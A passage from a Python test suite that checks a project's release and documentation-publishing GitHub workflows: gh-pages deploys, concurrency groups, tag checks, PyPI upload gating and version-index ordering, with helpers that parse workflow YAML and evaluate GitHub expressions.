            "why it still matters": "a tag named on a dispatch is for a release pypi.org holds, "
            "which passed it in Publish before its upload",
        }
        missing = [what for what, claim in claims.items() if claim not in said]
        assert not missing, f"docs.yml no longer says {missing}"
        assert "every check a release's run makes" not in said
        assert "does not state - documentation of a version PyPI never received" not in said
        assert "has been through no Publish" not in said

    def test_the_changelog_says_which_release_is_published_by_hand(self) -> None:
        """20:I3 in the entry, and in the opening's item naming it: what the route by hand
        refuses, and what becomes of a release pypi.org never received."""
        said = flattened(UNRELEASED)
        claims = {
            "the entry, what it refuses": "and refuses, before anything is built, a version "
            "pypi.org holds no file of.",
            "the entry, a release pypi.org never received": "A release that never reached "
            "pypi.org is not published so: it is deleted with its tag and created again, as the "
            "developer page's steps of a release say.",
            "the opening's item": "naming the release's tag as `tag`, which refuses a version "
            "pypi.org holds no file of; a release that never reached pypi.org is deleted with its "
            "tag and created again.",
        }
        missing = [what for what, claim in claims.items() if claim not in said]
        assert not missing, f"the changelog no longer says {missing}"
        assert "through the checks a release's run makes" not in said

    def test_a_release_named_by_hand_lands_under_its_tag(
        self, tmp_path: Path, git: dict[str, str]
    ) -> None:
        """The deploy job's steps for a dispatch from master naming a release's tag, over the
        site a release finds: it lands as a release Publish published does - under its tag, the
        index crowning it - and the commit saying so names the commit the tag names, not
        master's, which the dispatch ran on."""
        origin = self.site(tmp_path)
        dispatched = started_by("workflow_dispatch", "refs/heads/master", tag="v0.12.0")
        done = self.publish(self.workspace(tmp_path, origin, "release"), dispatched, git)
        assert done.returncode == 0, done.stdout + done.stderr
        held = self.git_in(origin, "ls-tree", "--name-only", "gh-pages").split()
        assert "v0.12.0" in held, f"the release is not published under its tag: the site is {held}"
        assert self.git_in(origin, "show", "gh-pages:v0.12.0/index.html") == "release\n"
        assert self.git_in(origin, "show", "gh-pages:latest/index.html") == "latest as it was\n"
        assert json.loads(self.git_in(origin, "show", "gh-pages:versions.json")) == {
            "stable": "v0.12.0",
            "versions": ["latest", "v0.12.0", "v0.11.0"],
        }
        assert self.git_in(origin, "log", "-1", "--format=%s", "gh-pages") == (
            f"docs: publish v0.12.0 from {TAGGED}\n"
        )

    @staticmethod
    def publishing_this_documentation() -> str:
        """The developer page's section on the site, its line breaks flattened."""
        page = PAGES["docs/developer_documentation.rst"]
        section = page.split("\nPublishing this documentation\n", 1)[1]
        return flattened(section.split("\n.. _publishing-a-release:", 1)[0])

    def test_the_page_says_a_release_s_documentation_waits_for_publish(self) -> None:
        """20:I3 where a maintainer reads it: what deploys, why a release waits for Publish
        and what not waiting cost, what starts a release's run and what it builds, what a
        failed Publish costs, which release is published by hand and what that run checks and
        cannot, and what writes a version's directory."""
        said = self.publishing_this_documentation()
        claims = {
            "what deploys": "deploys on a push to ``master`` and for a release - the release "
            "once ``publish.yml`` has published it",
            "why a release waits": "a release can be one Publish refuses",
            "what not waiting cost": "became the version its root redirects to",
            "what a release starts": "the release starts no documentation run",
            "when a release's run goes on": "builds and deploys only if Publish's run was a "
            "release's and succeeded",
            "what it builds": "from the commit the release's tag names, and under the tag",
            "what an older release still does": "GitHub runs a release's workflows from its tag, "
            "so that commit's own ``docs.yml`` still publishes it on the release event",
            "what re-run publishes a failed release": "with *Re-run failed jobs*, which runs "
            "again only the jobs that failed",
            "why re-running every job cannot": "*Re-run all jobs* cannot pass once the release is "
            "on PyPI",
            "which release is published by hand": "A release pypi.org holds whose Publish no "
            "re-run can finish",
            "what publishes a release no re-run can finish": "is published by hand: run "
            "*Documentation* from ``master`` with the release's tag as ``tag``",
            "what that run builds and refuses": "builds the commit the tag names, refuses a tag "
            "that is not ``v`` followed by the version ``pyproject.toml`` states at that commit, "
            "as Publish does",
            "what it asks pypi.org": "and refuses, before anything is built, a version pypi.org "
            "holds no file of, read off the index's json",
            "what it cannot check": "What it cannot check is what a release's run reads "
            "besides, Publish's success, every job of it",
            "what that costs": "a release whose ``.vsix`` was never attached is published all "
            "the same",
            "a release pypi.org never received": "A release that never reached pypi.org is not "
            "published by hand",
            "what is done with one": "it is deleted with its tag and created again",
            "what writes a version": "that release, once Publish has published it",
            "what rewrites one": "only by a re-run of that release's run, or by a dispatch "
            "naming its tag",
            "what rebuilds one": "nothing rebuilds a released version but a re-run of that "
            "release's run, or a dispatch naming its tag",
            "what a dispatch replaces": "replaces the directory whole, so that a dispatch naming "
            "the wrong tag rewrites that release's documentation",
            "what the deploy job names": "the Publish run it waits for",
            "why the Publish run is read": "a workflow called Publish in a pull request from a "
            "fork completes as well",
        }
        missing = [what for what, claim in claims.items() if claim not in said]
        assert not missing, f"the developer page no longer says {missing}"
        assert "a published release" not in said, "the page still has a release deploy itself"
        assert "every check a release's run makes" not in said, (
            "the page still has the route by hand make every check a release's run makes"
        )
        assert "nothing rebuilds a released version." not in said, (
            "the page still has nothing rebuild a released version"
        )

    def test_the_workflow_says_which_runs_write_a_release_s_directory_again(self) -> None:
        """A release's directory is written once Publish has published it, and again only by a
        re-run of that release's run or by a dispatch naming its tag, which builds the tag's
        commit and replaces the directory whole. The workflow said nothing else writes it again,
        which a dispatch naming the wrong tag would make untrue in silence."""
        said = comments_of(DOCS_WORKFLOW)
        claims = {
            "what writes it again": "which is written again only by a re-run of that release's "
            "run, or by a dispatch naming its tag (below), which builds the tag's commit and "
            "replaces the directory whole",
            "what a wrong tag costs": "so a dispatch naming the wrong tag rewrites that release's "
            "documentation",
        }
        missing = [what for what, claim in claims.items() if claim not in said]
        assert not missing, f"docs.yml no longer says {missing}"
        assert "nothing else writes to that directory again" not in said

    def group(self, context: dict[str, Any]) -> tuple[str, bool]:
        """The concurrency group a run is put in over ``context``, and whether it cancels the
        run going in it."""
        top = DOCS_WORKFLOW.split("\nconcurrency:\n", 1)[1]
        block = re.split(r"\n(?=\S)", top, maxsplit=1)[0] + "\n"
        group, cancels = setting(block, "group", 2), setting(block, "cancel-in-progress", 2)
        assert group is not None and cancels is not None, "the workflow has no concurrency group"
        return text_of(evaluated(group, context)), truthy(evaluated(cancels, context))

    @pytest.mark.parametrize(
        "release",
        [completed(), started_by("workflow_dispatch", "refs/heads/master", "v0.12.0", "45")],
        ids=["a release Publish published", "a release named by hand"],
    )
    def test_a_release_s_run_is_alone_in_its_group(self, release: dict[str, Any]) -> None:
        """20:M5. GitHub keeps one run going and one waiting in a concurrency group, and cancels
        the waiting one when another arrives. A release's run waiting behind master's was
        therefore cancelled by the next push to master, with nothing red and no directory for
        the release. Alone in a group of its own, a release's run never waits, and so is never
        the waiting run anything replaces - not master's, not another release's, not a re-run
        of its own Publish - whether Publish's completion started it or a dispatch naming its
        tag did."""
        group, cancels = self.group(release)
        others = {
            self.group(other)[0]
            for other in (
                started_by("push", "refs/heads/master"),
                started_by("workflow_dispatch", "refs/heads/master"),
                started_by("workflow_dispatch", "refs/heads/feature"),
                started_by("pull_request", "refs/pull/5/merge"),
                started_by("workflow_dispatch", "refs/heads/master", "v0.12.0", "46"),
                completed(run_id="43"),
                completed(head_branch="v0.11.1", run_id="44"),
            )
        }
        assert group not in others, f"a release's run waits in {group} with other runs"
        assert not cancels, "a release's run cancels the run going in its group"

    def test_master_s_runs_still_queue_and_a_pull_request_s_are_superseded(self) -> None:
        """What did not change: master's deploys wait behind one another, so that two never
        push at once, and a pull request's newer build replaces the one it supersedes."""
        queued = ("docs-publish", False)
        assert self.group(started_by("push", "refs/heads/master")) == queued
        assert self.group(started_by("workflow_dispatch", "refs/heads/master")) == queued
        assert self.group(started_by("pull_request", "refs/pull/5/merge")) == (
            "docs-refs/pull/5/merge",
            True,
        )

    @pytest.mark.parametrize(
        ("first", "directory", "versions"),
        [
            (started_by("push", "refs/heads/master"), "latest", ["latest", "v0.12.0", "v0.11.0"]),
            (
                completed(head_branch="v0.11.1", run_id="43"),
                "v0.11.1",
                ["latest", "v0.12.0", "v0.11.1", "v0.11.0"],
            ),
        ],
        ids=["master's", "another release's"],
    )
    def test_a_deploy_the_branch_moved_under_publishes_over_what_it_now_holds(
        self,
        tmp_path: Path,
        git: dict[str, str],
        first: dict[str, Any],
        directory: str,
        versions: list[str],
    ) -> None:
        """20:M5's second half. With a release's run waiting in no group, its deploy and
        another can run at once, each holding ``gh-pages`` as its checkout found it: the second
        to push is refused, and a merge would not do, since both rewrote ``versions.json`` and
        the root redirect. Both deploys check the site out here before either pushes, and the
        second publishes over what the first left - the first's directory kept, the index
        rewritten over both, and the branch's history unbroken."""
        origin = self.site(tmp_path)
        release = self.workspace(tmp_path, origin, "release")
        other = self.workspace(tmp_path, origin, "other")
        landed = self.publish(other, first, git)
        assert landed.returncode == 0, landed.stdout + landed.stderr
        done = self.publish(release, completed(), git)
        assert done.returncode == 0, done.stdout + done.stderr
        assert "attempt 1: the push was refused" in done.stdout, "the branch never moved"
        assert json.loads(self.git_in(origin, "show", "gh-pages:versions.json")) == {
            "stable": "v0.12.0",
            "versions": versions,
        }
        assert self.git_in(origin, "show", f"gh-pages:{directory}/index.html") == "other\n"
        assert self.git_in(origin, "show", "gh-pages:v0.12.0/index.html") == "release\n"
        published = self.git_in(origin, "log", "--format=%s", "gh-pages").splitlines()
        assert published[0] == f"docs: publish v0.12.0 from {TAGGED}"
        assert published[1].startswith(f"docs: publish {directory} from ")

    def test_a_push_refused_every_time_fails_saying_so(
        self, tmp_path: Path, git: dict[str, str]
    ) -> None:
        """Taking the branch again is for a branch that moved: a push the remote refuses every
        time - a token that may not write, a protected branch - is tried five times, and the
        run then fails saying what happened, with the site as it was."""
        origin = self.site(tmp_path)
        hook = origin / "hooks" / "pre-receive"
        hook.write_bytes(b"#!/bin/sh\necho 'refused by the test'\nexit 1\n")
        hook.chmod(0o755)
        done = self.publish(self.workspace(tmp_path, origin, "release"), completed(), git)
        assert done.returncode == 1, done.stdout + done.stderr
        attempts = re.findall(r"^attempt (\d+): the push was refused", done.stdout, re.M)
        assert attempts == ["1", "2", "3", "4", "5"], done.stdout
        assert "::error::gh-pages refused the push of v0.12.0 five times" in done.stdout
        assert "Nothing of v0.12.0 is published" in done.stdout
        held = self.git_in(origin, "ls-tree", "--name-only", "gh-pages").split()
        assert "v0.12.0" not in held, f"a refused push published something: {held}"

    def test_the_page_says_a_push_to_master_cannot_cancel_a_release_s_run(self) -> None:
        """20:M5 where a maintainer reads it, beside what a release's documentation does: what
        GitHub does with a group's waiting run, what that cost a release, what holds now, and
        what two deploys at once do."""
        said = self.publishing_this_documentation()
        claims = {
            "what holds": "A release's run is alone in a concurrency group of its own, so a push "
            "to ``master`` cannot cancel it.",
            "what GitHub does": "cancels the waiting one when another arrives",
            "why master's may queue": "``master``'s runs share a group, where that costs nothing",
            "what queueing cost a release": "a release's run waiting there was cancelled by the "
            "next merge",
            "what a dispatch off master costs": "A dispatch on another branch naming no tag waits "
            "in ``master``'s group as well, and deploys nothing, so when it replaces ``master``'s "
            "waiting run, ``latest`` stays a push behind until the next push",
            "what follows": "A release's deploy and ``master``'s can therefore run at once",
            "what a refused push does": "puts its own directory back on it, rewrites the index "
            "from that, and pushes again",
        }
        missing = [what for what, claim in claims.items() if claim not in said]
        assert not missing, f"the developer page no longer says {missing}"

    def test_the_deployment_is_read_back_from_the_site_it_published_to(self) -> None:
        """The branch is the site, and a push that lands is still not proof that it is served.

        When the branch and the site were two publishes - a git push and an artifact handed
        to Pages - they parted twice while every step reported success: a release sat in
        the archive, named in the version index beside it, while the site went on serving a
        build assembled before the release existed - a complete set of documentation at a
        url that answered 404, with nothing red anywhere to say so. Serving the branch
        removed the second publish; a Pages source left on the wrong setting would bring the
        silence back.

        So the run ends by reading back what it just published, which is the only statement
        about the site that is made from outside the machinery that writes it.
        """
        pushed = DOCS_WORKFLOW.split("git -C site push origin gh-pages", 1)
        assert len(pushed) == 2, "the workflow no longer publishes by pushing the branch once"
        after = pushed[1]
        assert "versions.json" in after and "${SLOT}" in after, (
            "nothing after the push checks that the site serves the version just published, "
            "so a site one build behind reports success"
        )
        assert "cb=" in after, (
            "the read back is cacheable, so an edge answering for the previous build passes"
        )

    def test_a_release_tag_has_to_carry_its_prefix(self) -> None:
        """The ``v`` is load bearing, and both workflows have to insist on it.

        A release is published under a directory named after its tag, and the version menu
        lists only the directories starting with ``v``. So a tag of ``0.5.0`` deploys a
        complete copy of the documentation to a url nothing links to, leaves the root
        redirecting at ``latest``, and reports success. It happened once, because the
        version check stripped an optional ``v`` before comparing and so accepted both
        spellings; what caught it was an unrelated environment rule.
        """
        assert '"$GITHUB_REF_NAME" != "v$version"' in PUBLISH_WORKFLOW, (
            "the release tag is compared without its prefix, which accepts a tag the "
            "documentation site cannot publish under"
        )
        assert "v[0-9]*)" in DOCS_WORKFLOW, (
            "the deployment no longer refuses a tag the version menu would never list"
        )

    def test_nothing_is_published_under_an_unchecked_tag(self) -> None:
        """The tag check lives in one job, so every job that publishes has to be behind it.

        The extension job names the .vsix it uploads after the tag. Left needing only the
        test job it ran beside the check rather than after it, which for an upload onto a
        published release is the wrong side to be on.
        """
        extension = PUBLISH_WORKFLOW.split("\n  extension:\n", 1)[1]
        needs = next(line for line in extension.splitlines() if line.strip().startswith("needs:"))
        assert "build" in needs, (
            f"the extension is published without waiting for the tag check: {needs.strip()}"
        )

    def test_the_index_upload_is_reachable_only_from_a_tag(self) -> None:
        """``workflow_dispatch`` is the dry run, and a dry run may not reach pypi.org.

        The dispatch offers a ``pypi`` target and runs on whichever ref it was started from.
        Gated on that input alone, a run started on a feature branch built whatever
        ``pyproject.toml`` said *there* and uploaded it - immutably, under no tag, with the
        tag check skipped (it is a release only step), no ``.vsix`` and no documentation
        directory, all of which are release only too. An index accepts a file name once and
        for ever, so the only way back from that is the next version number.
        """
        job = PUBLISH_WORKFLOW.split("\n  publish-pypi:\n", 1)[1]
        condition = next(line for line in job.splitlines() if line.strip().startswith("if:"))
        assert "startsWith(github.ref, 'refs/tags/v')" in condition, (
            f"a dispatch from any ref at all can upload to pypi.org: {condition.strip()}"
        )

    def test_the_tag_check_covers_every_run_that_can_upload(self) -> None:
        """Whatever may publish has to have had its tag compared with what was built.

        The check exists because the version lives in ``pyproject.toml`` and the tag is typed
        by hand. Running it for the release event only left the other door - a dispatch from a
        tag - opening onto an upload whose file name nobody had compared with anything.
        """
        step = PUBLISH_WORKFLOW.split("name: Check tag matches package version\n", 1)[1]
        condition = next(line for line in step.splitlines() if line.strip().startswith("if:"))
        assert "github.event_name == 'release'" in condition, (
            f"a release no longer has its tag compared with the version: {condition.strip()}"
        )
        assert "startsWith(github.ref, 'refs/tags/v')" in condition, (
            f"a dispatch from a tag uploads without the tag being checked: {condition.strip()}"
        )

    def test_the_site_is_published_by_pushing_the_branch(self) -> None:
        """Pages serves ``gh-pages`` itself, and nothing hands it a second copy.

        It used to receive both: the workflow pushed the branch *and* uploaded an artifact
        assembled from it. ``actions/deploy-pages`` addresses a deployment by commit sha, and a
        release tag points at the commit master's own push has already deployed - so the
        release's deployment was a duplicate id, discarded, and the action reported success in
        five seconds while the site went on serving the earlier build. It cost 0.6.0 and 0.7.0,
        and both times every step of every job was green.

        Nothing a reader can see distinguishes the two arrangements, which is why the one that
        works is pinned here. The check this replaced kept the branch's git directory out of
        the uploaded artifact; with no artifact, there is no directory to hand anywhere.
        """
        assert "uses: actions/deploy-pages" not in DOCS_WORKFLOW, (
            "the site is deployed as an artifact again: that is keyed by commit sha, so a "
            "release whose tag sits on an already deployed commit is silently discarded"
        )
        assert "uses: actions/upload-pages-artifact" not in DOCS_WORKFLOW, (
            "a second copy of the site is uploaded beside the branch that is the site"
        )
        assert "git -C site push origin gh-pages" in DOCS_WORKFLOW, (
            "the workflow no longer publishes by pushing the branch Pages serves"
        )

    def test_the_workflow_says_why_the_branch_needs_its_nojekyll(self) -> None:
        """20:M12. The comment beside ``.nojekyll`` said that an artifact this workflow uploaded
        was served without Jekyll, and that the file was written so that the Pages source could
        move to the branch. The source has moved: Pages serves the branch, the workflow uploads
        no artifact Pages serves, and the file is what keeps Jekyll off the site."""
        said = comments_of(DOCS_WORKFLOW)
        claims = {
            "why it is needed": "Pages serves this branch, so the .nojekyll at its root is what "
            "keeps Jekyll off every version the branch holds",
            "what would not notice": "the read-back below asks for a page and the version index, "
            "and would not notice its loss",
        }
        missing = [what for what, claim in claims.items() if claim not in said]
        assert not missing, f"docs.yml no longer says {missing}"
        assert "currently uploads" not in said
        assert "touch site/.nojekyll" in uncommented(DOCS_WORKFLOW)


class TestTheVersionIndexOfTheSite:
    """What a reader arriving at the root of the documentation site lands on.

    The menu on every page reads ``versions.json``, including the pages of versions published
    long before the one being deployed, and the root of the site redirects to whichever
    version that file calls stable. Both are written by ``tools/site_versions.py``, which the
    deploy job runs; it used to be a heredoc inside the workflow, where nothing could reach it
    and the rule it carried - the newest tag is stable - would have crowned the first release
    candidate published and labelled it "(stable)" beside the release it leads to.
    """

    def site(self, tmp_path: Path, *names: str) -> Path:
        site = tmp_path / f"site{len(list(tmp_path.iterdir()))}"
        site.mkdir()
        for name in names:
            (site / name).mkdir()
        return site

    def index(self, site: Path) -> dict[str, Any]:
        site_versions.write_index(site)
        loaded: dict[str, Any] = json.loads((site / "versions.json").read_text(encoding="utf-8"))
        return loaded

    def test_the_only_release_is_the_stable_one(self, tmp_path: Path) -> None:
        site = self.site(tmp_path, "latest", "v0.9.0")
        assert self.index(site) == {"stable": "v0.9.0", "versions": ["latest", "v0.9.0"]}

    def test_a_release_candidate_is_listed_and_is_not_stable(self, tmp_path: Path) -> None:
        """The case that made this a script: publishing ``v0.10.0rc1`` beside ``v0.9.0``.

        Its directory sorts above every ``v0.9.x`` - it *is* the newer version - so the rule
        "stable is the newest tag" pointed the root of the site at a release candidate while
        the version anybody could install was the one below it.
        """
        site = self.site(tmp_path, "latest", "v0.9.0", "v0.10.0rc1")
        assert self.index(site) == {
            "stable": "v0.9.0",
            "versions": ["latest", "v0.10.0rc1", "v0.9.0"],
        }

    def test_the_release_the_candidate_led_to_takes_over(self, tmp_path: Path) -> None:
        site = self.site(tmp_path, "latest", "v0.9.0", "v0.10.0rc1", "v0.10.0")
        assert self.index(site) == {
            "stable": "v0.10.0",
            "versions": ["latest", "v0.10.0", "v0.10.0rc1", "v0.9.0"],
        }

    def test_a_hotfix_on_the_old_line_does_not_take_the_site_back(self, tmp_path: Path) -> None:
        """``v0.9.1`` published after ``v0.10.0`` is older, whatever its publication date.

        The index is rewritten from what is on disk, which carries no dates - only the
        versions - so this holds by the ordering rather than by remembering anything.
        """
        site = self.site(tmp_path, "latest", "v0.9.0", "v0.10.0rc1", "v0.10.0", "v0.9.1")
        assert self.index(site) == {
            "stable": "v0.10.0",
            "versions": ["latest", "v0.10.0", "v0.10.0rc1", "v0.9.1", "v0.9.0"],
        }

    def test_before_the_first_release_the_root_lands_on_latest(self, tmp_path: Path) -> None:
        """With no release published there is nothing else to land on - a candidate included."""
        assert self.index(self.site(tmp_path, "latest"))["stable"] == "latest"
        assert self.index(self.site(tmp_path, "v0.10.0rc1")) == {
            "stable": "latest",
            "versions": ["v0.10.0rc1"],
        }

    def test_only_version_directories_are_listed(self, tmp_path: Path) -> None:
        """The branch is the site: ``.nojekyll``, the index itself and anything else pushed."""
        site = self.site(tmp_path, "latest", "v0.9.0", "assets")
        (site / "CNAME").write_text("example.com\n", encoding="utf-8")
        assert self.index(site) == {"stable": "v0.9.0", "versions": ["latest", "v0.9.0"]}

    def test_numbers_are_compared_as_numbers(self, tmp_path: Path) -> None:
        """``v0.10.0`` is newer than ``v0.9.0``; sorted as text it is not."""
        site = self.site(tmp_path, "v0.9.0", "v0.10.0", "v0.2.0")
        assert self.index(site)["versions"] == ["v0.10.0", "v0.9.0", "v0.2.0"]

    def test_the_root_redirects_to_the_stable_version(self, tmp_path: Path) -> None:
        site = self.site(tmp_path, "latest", "v0.9.0", "v0.10.0rc1")
        site_versions.write_index(site)
        page = (site / "index.html").read_text(encoding="utf-8")
        assert 'content="0; url=./v0.9.0/"' in page
        assert 'href="./v0.9.0/"' in page
        assert "v0.10.0rc1" not in page

    def test_the_run_says_what_it_published(self, tmp_path: Path) -> None:
        """The deploy job's log line, which is all a reader of a run sees of this."""
        site = self.site(tmp_path, "latest", "v0.9.0", "v0.10.0rc1")
        assert site_versions.write_index(site) == (
            "stable is v0.9.0, versions are latest, v0.10.0rc1, v0.9.0"
        )

    def test_the_script_is_what_the_workflow_runs(self) -> None:
        """Pinning the orderings above is worth nothing if the workflow inlines them again."""
        assert "tools/site_versions.py" in DOCS_WORKFLOW, (
            "the deploy job no longer runs the script these orderings are pinned on"
        )
        assert "def order(" not in DOCS_WORKFLOW, (
            "the version index is computed inside the workflow again, where no test reaches it"
        )

    def test_the_sdist_carries_it(self) -> None:
        """The suite runs from the sdist, so what the suite imports has to be in the sdist."""
        metadata = tomllib.loads((ROOT / "pyproject.toml").read_text(encoding="utf-8"))
        assert "/tools" in metadata["tool"]["hatch"]["build"]["targets"]["sdist"]["include"]


def job(workflow: str, name: str) -> str:
    """One job of a workflow, from its key to the key of the next one."""
    assert f"\n  {name}:\n" in workflow, f"the workflow has no job called {name}"
    body = workflow.split(f"\n  {name}:\n", 1)[1]
    return re.split(r"\n  [a-z][\w-]*:\n", body, maxsplit=1)[0]


def job_names(workflow: str) -> list[str]:
    """The key of every job of a workflow, in order. The pattern is checked against three jobs
    ``ci.yml`` has, so that one missing any of them fails every test reading this list, rather
    than leaving that job out of it in silence."""
    names = re.findall(r"^  ([a-z][\w-]*):\n", workflow.split("\njobs:\n", 1)[1], re.M)
    assert {"test", "lint", "gui"} <= set(names), f"the jobs of the workflow are read as {names}"
    return names


def uncommented(text: str) -> str:
    """What a workflow or a script runs, its comments left out."""
    return "\n".join(line for line in text.splitlines() if not line.lstrip().startswith("#"))


def comments_of(text: str) -> str:
    """What a workflow, a requirements file or a manifest says in its comments, as one line of
    prose: each comment line without its ``#``, the lines flattened as a page's are."""
    said = [line.lstrip()[1:] for line in text.splitlines() if line.lstrip().startswith("#")]
    return flattened(" ".join(said)).strip()


def step(job_text: str, name: str) -> str:
    """One step of a job, from its ``- name:`` line to the next step."""
    assert f"- name: {name}\n" in job_text, f"the job has no step called {name}"
    return re.split(r"\n      - ", job_text.split(f"- name: {name}\n", 1)[1], maxsplit=1)[0]


def run_step(
    step_text: str, cwd: Path, *, stand_ins: str = "", **variables: str
) -> subprocess.CompletedProcess[str]:
    """A step's ``run:`` script, a ``|`` block or a single line, run the way the runner runs
    one: ``bash -e``, in ``cwd``.

    The variables are exported by the script itself rather than handed over in the environment
    of the process, so that a bash that does not inherit it - WSL's, on windows - sees them too.
    ``python3`` and ``python`` are this interpreter: the runner's own is what a step calls
    ``python3``, a job's setup-python is what it calls ``python``, and a windows machine may
    have neither by those names. ``stand_ins`` is bash defining functions that stand in for the
    programs a step calls, ``curl`` asking an index, say: bash runs a function before a program
    of its name.
    """
    block = re.search(r"^        run: (?:\|\n((?: {10}.*\n|\n)*)|(.+)\n)", step_text + "\n", re.M)
    assert block is not None, "the step runs no script"
    script = block.group(2) + "\n" if block.group(1) is None else textwrap.dedent(block.group(1))
    bash = shutil.which("bash")
    assert bash is not None, "the workflow's scripts are bash, so bash is needed to run them"
    exports = "".join(f"export {name}={shlex.quote(value)}\n" for name, value in variables.items())
    interpreter = shlex.quote(Path(sys.executable).as_posix())
    pythons = f'python3() {{ {interpreter} "$@"; }}\npython() {{ {interpreter} "$@"; }}\n'
    return subprocess.run(
        [bash, "-e", "-c", pythons + stand_ins + exports + script],
        cwd=cwd,
        capture_output=True,
        text=True,
        check=False,
    )


def steps_of(job_text: str) -> list[str]:
    """Every step of a job in order, each from the line after its ``- `` to the next step."""
    return re.split(r"^      - ", job_text.split("\n    steps:\n", 1)[1], flags=re.M)[1:]


def setting(text: str, key: str, indent: int) -> str | None:
    """The value of ``key`` at ``indent`` spaces of a workflow's text - a plain one as written, a
    folded one (``>-``) joined as YAML joins it - or None where the key is not set."""
    pad = " " * indent
    found = re.search(
        rf"^{pad}{re.escape(key)}: *(?:>-\n((?:{pad}  .*\n)+)|(.+)\n)", text + "\n", re.M
    )
    if found is None:
        return None
    if found.group(1) is None:
        return found.group(2).strip()
    return " ".join(line.strip() for line in found.group(1).splitlines())


def events(workflow: str) -> dict[str, str]:
    """The events a workflow runs on, each with the lines configuring it."""
    block = re.split(r"\n(?=\S)", workflow.split("\non:\n", 1)[1], maxsplit=1)[0]
    found = re.split(r"^  ([a-z_]+):", block, flags=re.M)
    return dict(zip(found[1::2], found[2::2], strict=True))


CONTEXTS = frozenset({"github", "inputs", "steps", "needs", "env", "vars", "matrix", "runner"})
"""The contexts an expression may read: a word naming none of them - ``true``, a function this
reader does not know - is refused, rather than read as a property nothing holds."""

JSON_NUMBER = re.compile(r"-?(?:0|[1-9]\d*)(?:\.\d+)?(?:[eE][+-]?\d+)?")


def truthy(value: Any) -> bool:
    """GitHub's truth: null, false, 0 and the empty string are false, and nothing else is."""
    return value not in (None, False, 0, "")


def text_of(value: Any) -> str:
    """A value as GitHub writes it into a string: null as nothing, a boolean in lower case."""
    if value is None:
        return ""
    return str(value).lower() if isinstance(value, bool) else str(value)


def number_of(value: Any) -> float | None:
    """A value as GitHub turns one into a number to compare it with a value of another type:
    null and the empty string are 0, a boolean 1 or 0, a string the number it spells; None
    stands for NaN, which is equal to nothing."""
    if value is None or value == "":
        return 0.0
    if isinstance(value, bool | int | float):
        return float(value)
    if isinstance(value, str) and JSON_NUMBER.fullmatch(value.strip()):
        return float(value)
    return None


def equal(left: Any, right: Any) -> bool:
    """``==`` as GitHub has it: two strings whatever their case, two values of one type as they
    are, and values of two types as numbers."""
    if isinstance(left, str) and isinstance(right, str):
        return left.casefold() == right.casefold()
    if type(left) is type(right):
        return bool(left == right)
    number = number_of(left)
    return number is not None and number == number_of(right)


def ordered(left: Any, operator: str, right: Any) -> bool:
    """``<``, ``<=``, ``>`` or ``>=`` as GitHub has them: both values read as numbers, the way
    ``==`` reads values of two types, and NaN in no order with anything. Two strings, which it
    compares otherwise, are refused rather than read wrong."""
    assert not (isinstance(left, str) and isinstance(right, str)), f"{left!r} {operator} {right!r}"
    first, second = number_of(left), number_of(right)
    if first is None or second is None:
        return False
    return {
        "<": first < second,
        "<=": first <= second,
        ">": first > second,
        ">=": first >= second,
    }[operator]


class Expression:
    """A GitHub Actions expression, evaluated over a context as the runner evaluates one.

    It reads what the workflows write - string and number literals, the contexts' dotted names,
    ``!``, ``<``, ``<=``, ``>``, ``>=``, ``==``, ``!=``, ``&&``, ``||``, parentheses,
    ``format()`` and ``startsWith()`` - and refuses anything else, so that a condition it cannot
    read fails the test reading it instead of being read wrong. As GitHub documents the
    language: the comparisons bind tighter than ``==`` and ``!=``, ``&&`` tighter than ``||``,
    both of which evaluate to one of their operands, and a property the context does not hold
    is null.
    """

    TOKEN = re.compile(
        r"\s*('(?:[^']|'')*'|==|!=|<=|>=|&&|\|\||[!(),<>]|\d+(?:\.\d+)?|[A-Za-z_][\w.-]*)"
    )

    def __init__(self, text: str, context: dict[str, Any]) -> None:
        self.text, self.context, self.at = text.strip(), context, 0
        self.tokens: list[str] = []
        position = 0
        while position < len(self.text):
            found = self.TOKEN.match(self.text, position)
            assert found is not None, f"cannot read {self.text[position:]!r} in {self.text!r}"
            self.tokens.append(found.group(1))
            position = found.end()

    def value(self) -> Any:
        result = self.alternative()
        assert self.at == len(self.tokens), f"cannot read {self.tokens[self.at :]} in {self.text!r}"
        return result

    def peek(self) -> str | None:
        return self.tokens[self.at] if self.at < len(self.tokens) else None

    def take(self) -> str:
        assert self.at < len(self.tokens), f"{self.text!r} ends where something more is expected"
        self.at += 1
        return self.tokens[self.at - 1]

    def alternative(self) -> Any:
        left = self.conjunction()
        while self.peek() == "||":
            self.take()
            right = self.conjunction()
            left = left if truthy(left) else right
        return left

    def conjunction(self) -> Any:
        left = self.comparison()
        while self.peek() == "&&":
            self.take()
            right = self.comparison()
            left = right if truthy(left) else left
        return left

    def comparison(self) -> Any:
        left = self.relation()
        while self.peek() in ("==", "!="):
            same = self.take() == "=="
            left = equal(left, self.relation()) == same
        return left

    def relation(self) -> Any:
        left = self.negation()
        while self.peek() in ("<", "<=", ">", ">="):
            operator = self.take()
            left = ordered(left, operator, self.negation())
        return left

    def negation(self) -> Any:
        if self.peek() == "!":
            self.take()
            return not truthy(self.negation())
        return self.operand()

    def operand(self) -> Any:
        token = self.take()
        if token == "(":
            inner = self.alternative()
            assert self.take() == ")", f"a parenthesis is left open in {self.text!r}"
            return inner
        if token.startswith("'"):
            return token[1:-1].replace("''", "'")
        if token[0].isdigit():
            return float(token)
        if self.peek() == "(":
            assert token in ("format", "startsWith"), f"{token}() is not read, in {self.text!r}"
            self.take()
            arguments = [self.alternative()]
            while self.peek() == ",":
                self.take()
                arguments.append(self.alternative())
            assert self.take() == ")", f"a call is left open in {self.text!r}"
            if token == "startsWith":
                # Case aside, as every comparison of strings GitHub makes.
                text, start = (text_of(argument).casefold() for argument in arguments)
                return text.startswith(start)
            return re.sub(
                r"\{\{|\}\}|\{(\d+)\}",
                lambda found: (
                    found.group(0)[0]
                    if found.group(1) is None
                    else text_of(arguments[1 + int(found.group(1))])
                ),
                text_of(arguments[0]),
            )
        root, *path = token.split(".")
        assert root in CONTEXTS, f"{token} is not read here, in {self.text!r}"
        found: Any = self.context.get(root)
        for key in path:
            found = found.get(key) if isinstance(found, dict) else None
        return found


def evaluated(text: str, context: dict[str, Any]) -> Any:
    """A workflow value over ``context``: an expression standing alone keeps its type, as an
    ``if:`` or a ``cancel-in-progress:`` has it, and one inside other text is written into it."""
    alone = re.fullmatch(r"\$\{\{(.*)\}\}", text.strip(), re.S)
    if alone is not None and "${{" not in alone.group(1):
        return Expression(alone.group(1), context).value()
    return re.sub(
        r"\$\{\{(.*?)\}\}",
